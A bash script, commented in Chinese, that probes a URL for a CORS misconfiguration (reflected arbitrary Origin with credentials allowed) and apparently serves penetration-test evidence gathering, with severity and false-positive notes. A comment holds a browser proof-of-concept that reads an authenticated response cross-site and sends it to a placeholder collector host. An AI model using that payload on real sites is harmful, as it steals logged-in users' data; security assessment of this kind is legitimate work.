#!/usr/bin/env bash
# CORS「任意 Origin 反射 + Access-Control-Allow-Credentials: true」取证脚本
# 用法: ./cors_reflect_probe.sh https://<target>/<path>
# 说明: 脚本自身用的 Origin 是 https://evil.example（仅作占位，不会真的出网到该域）
set -u
T="${1:?usage: $0 https://<target>/<path>}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS -k --noproxy '*' -A "$UA" --max-time 20)

echo '[*] 1) 带任意 Origin —— 看是否原样回显'
"${C[@]}" -H 'Origin: https://evil.example' -D hdr_reflect.txt "$T" -o body_reflect.bin
tr -d '\r' < hdr_reflect.txt | grep -iE '^(HTTP/|access-control-|content-type|set-cookie:)'
echo "[*] body bytes: $(wc -c < body_reflect.bin)"

echo
echo '[*] 2) 对照：不带 Origin —— 常见误配会退化成 ACAO:* + ACAC:true（浏览器规范下非法）'
"${C[@]}" -D hdr_plain.txt "$T" -o body_plain.bin
tr -d '\r' < hdr_plain.txt | grep -iE '^(HTTP/|access-control-|content-type)'
echo "[*] body bytes: $(wc -c < body_plain.bin)"

echo
echo '[*] 3) 预检：确认是否放行带凭据的自定义头/写方法'
"${C[@]}" -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: DELETE' \
  -H 'Access-Control-Request-Headers: authorization' \
  -D - "$T" -o /dev/null | tr -d '\r' | grep -iE '^(HTTP/|access-control-)'

echo
echo '[*] 4) 阳性判据'
echo '    access-control-allow-origin: https://evil.example   (原样回显，不是 *)'
echo '    access-control-allow-credentials: true              (允许携带 Cookie)'
echo '    两者同时出现 => 任意第三方站点可带受害者 Cookie 跨域读取该接口响应体'
echo '    若仅 ACAO:* + ACAC:true，则浏览器按 * 处理并拒绝带凭据，属配置误放但不可直接窃取响应'

# 浏览器侧最小 PoC（放到任意可控站点，受害者浏览器已登录目标域时执行）：
# <script>
# fetch('https://<target>/<path>', {credentials:'include'})
#   .then(r => r.text())
#   .then(t => location = 'https://<collector>/?d=' + encodeURIComponent(t));
# </script>
#
# 定级说明：
# - 只证明配置成立（回显 + 允许凭据）时，记 low：需要有「带会话鉴权的敏感接口」才能升级。
# - HttpOnly 不影响结论：JS 读不到 document.cookie，但 CORS 读到的是响应体本身。
# - 跨站携带 Cookie 还需要 Cookie SameSite=None; Secure（现代浏览器默认 Lax 会阻断）。
# - 常见失败/假阳性：CDN/WAF 覆盖 ACAO 头；接口未设 Vary: Origin 导致缓存串味；
#   返回 401/跳登录页（说明凭据不存在或接口本身要 token 头而非 Cookie，需另行验证）。
